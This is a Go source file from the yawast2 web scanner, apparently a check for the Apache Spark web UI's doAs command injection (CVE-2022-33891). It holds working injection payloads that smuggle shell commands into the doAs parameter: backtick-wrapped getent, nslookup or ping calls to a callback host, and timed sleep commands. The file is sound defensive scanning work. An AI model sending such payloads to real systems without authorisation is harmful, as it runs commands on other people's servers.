package apps

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/internal/software"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Spark{}) }

const ruleSparkDoAs = "app.spark.cve-2022-33891"

var (
	// sparkPage recognizes Spark's web UIs (master, worker, application,
	// history server): their logo and version.
	sparkPage = regexp.MustCompile(`spark-logo[\w-]*\.png`)
	// sparkDenied is the ACL filter's refusal of a doAs user.
	sparkDenied = regexp.MustCompile(`User \S+ is not authorized to access this page`)
	// sparkAffected are CVE-2022-33891's releases.
	sparkAffected = []string{"<=3.0.3", "3.1.1 - 3.1.2", "3.2.0 - 3.2.1"}
)

// sparkDelays are the sleeps the timing proof asks for, in seconds.
var sparkDelays = []int{4, 7}

// Spark checks Apache Spark's web UI for CVE-2022-33891 (3.0.3 and
// earlier, 3.1.1 to 3.1.2, 3.2.0 to 3.2.1): with ACLs on
// (spark.acls.enable, off by default), the UI checks the user a request's
// doAs parameter names by running "id -Gn <user>" in a shell, so a doAs
// of `command` runs it, without credentials. Metasploit's
// apache_spark_rce_cve_2022_33891 does this.
//
// The check first asks the UI with a random doAs user: refused (403, "User
// ... is not authorized"), ACLs are on; served, they're off and there's
// nothing to find. Then, by what the level allows:
//
//   - with --oob, a doAs that looks up the callback host (getent hosts,
//     nslookup, or ping): certain when it's looked up;
//   - at --level intrusive, doAs values that sleep 4 and then 7 seconds,
//     each answered that much later than a random user before and after:
//     certain;
//   - otherwise, the page's version in the affected releases with ACLs on:
//     firm, nothing run.
//
// Validated on 3.2.1 with and without ACLs and 3.2.2 in test/labs/spark.
type Spark struct{}

func (Spark) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.spark",
		Name: "Apache Spark doAs command injection (CVE-2022-33891)",
		Description: "On Apache Spark's web UI, asks with a random doAs user to see whether ACLs are on; if they are, " +
			"with --oob sends a doAs that looks up the callback host, and otherwise reports an affected version " +
			"(firm). At --level intrusive, doAs values that sleep, timed.",
		Phase:         engine.PhaseActive,
		Affects:       []engine.Affected{{Product: "apache_spark", Versions: sparkAffected}},
		Intrusiveness: engine.Safe,
		Escalates: []engine.Escalation{{Level: engine.Intrusive, Adds: "doAs values that sleep 4 and 7 seconds, " +
			"timed against a random user before and after: command execution confirmed without --oob."}},
		Tags:  []string{"apps", "spark", "rce", "injection"},
		Rules: []string{ruleSparkDoAs},
	}
}

// sparkUI is a collected page of Spark's web UI, and the version it shows.
func sparkUI(env *engine.Env) (*httpx.Exchange, string) {
	for _, ex := range pages(env) {
		if ex.Response.StatusCode != http.StatusOK || !isHTML(ex) || !sparkPage.Match(ex.Body) {
			continue
		}
		for _, d := range software.Identify(ex) {
			if d.Product == "apache_spark" {
				return ex, d.Version
			}
		}
		return ex, ""
	}
	return nil, ""
}

func sparkVersionAffected(v string) bool {
	pv, ok := versions.ParseVersion(v)
	if !ok {
		return false
	}
	for _, r := range sparkAffected {
		lo, hi, isRange := strings.Cut(r, " - ")
		switch {
		case strings.HasPrefix(r, "<="):
			h, _ := versions.ParseVersion(r[2:])
			if versions.Compare(pv, h) <= 0 {
				return true
			}
		case isRange:
			l, _ := versions.ParseVersion(lo)
			h, _ := versions.ParseVersion(hi)
			if versions.Compare(pv, l) >= 0 && versions.Compare(pv, h) <= 0 {
				return true
			}
		}
	}
	return false
}

// withDoAs is page's URL with doAs set to v.
func withDoAs(page *url.URL, v string) string {
	u := *page
	u.RawQuery = url.Values{"doAs": {v}}.Encode()
	return u.String()
}

func randomUser() string {
	b := make([]byte, 4)
	_, _ = rand.Read(b)
	return "yawast" + hex.EncodeToString(b)
}

func (Spark) Run(ctx context.Context, env *engine.Env) error {
	ui, version := sparkUI(env)
	if ui == nil {
		return nil
	}
	page := ui.Request.URL
	denied, err := env.HTTP.Get(ctx, withDoAs(page, randomUser()))
	if err != nil || denied.Response.StatusCode != http.StatusForbidden || !sparkDenied.Match(denied.Body) {
		return nil // ACLs off: doAs is ignored
	}
	loc := finding.Location{URL: page.String(), Method: http.MethodGet, Parameter: "doAs", ParameterIn: string(inject.LocQuery)}
	data := map[string]string{"version": version, "acls": "on: a random doAs user was refused (" + sparkDenied.FindString(string(denied.Body)) + ")"}

	if env.Settings.OOB != nil {
		sent := &inject.OOBProbe{}
		var payload string
		host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
			return finding.Finding{RuleID: ruleSparkDoAs, Confidence: finding.ConfidenceCertain, Location: loc,
				Evidence: inject.OOBEvidence(sent, payload, is, data)}, true
		})
		if ok {
			payload = fmt.Sprintf("`getent hosts %[1]s || nslookup %[1]s || ping -c 1 %[1]s`", host)
			if ex, err := env.HTTP.Get(ctx, withDoAs(page, payload)); err == nil {
				sent.Sent(ex)
			}
		}
	}
	if env.Allows(engine.Intrusive) {
		if ex, payload, timing := sparkTiming(ctx, env, page); ex != nil {
			ev := ex.Evidence()
			ev.Payload = payload
			data["timing"] = timing
			ev.Data = data
			env.Emit(finding.Finding{RuleID: ruleSparkDoAs, Confidence: finding.ConfidenceCertain, Location: loc, Evidence: ev})
			return nil
		}
	}
	if env.Settings.OOB == nil && sparkVersionAffected(version) {
		ev := denied.Evidence()
		ev.Highlight = sparkDenied.FindString(string(denied.Body))
		data["note"] = "an affected release with ACLs on; --oob, or --level intrusive, confirms it by running a command"
		ev.Data = data
		env.Emit(finding.Finding{RuleID: ruleSparkDoAs, Confidence: finding.ConfidenceFirm, Location: loc, Evidence: ev})
	}
	return nil
}

// sparkTiming asks for each of sparkDelays, between requests for a random
// user, and returns the last sleep's exchange when each took at least its
// delay longer than the controls around it.
func sparkTiming(ctx context.Context, env *engine.Env, page *url.URL) (*httpx.Exchange, string, string) {
	timed := func(v string) (*httpx.Exchange, time.Duration) {
		start := time.Now()
		ex, err := env.HTTP.Get(ctx, withDoAs(page, v))
		if err != nil {
			return nil, 0
		}
		return ex, time.Since(start)
	}
	var last *httpx.Exchange
	var payload string
	var notes []string
	for _, d := range sparkDelays {
		_, before := timed(randomUser())
		payload = fmt.Sprintf("`sleep %d`", d)
		ex, took := timed(payload)
		_, after := timed(randomUser())
		delay := time.Duration(d) * time.Second
		if ex == nil || took < delay || took-max(before, after) < delay-time.Second {
			return nil, "", ""
		}
		last = ex
		notes = append(notes, fmt.Sprintf("sleep %d answered in %.1fs (a random user: %.1fs, %.1fs)", d, took.Seconds(), before.Seconds(), after.Seconds()))
	}
	return last, payload, strings.Join(notes, "; ")
}
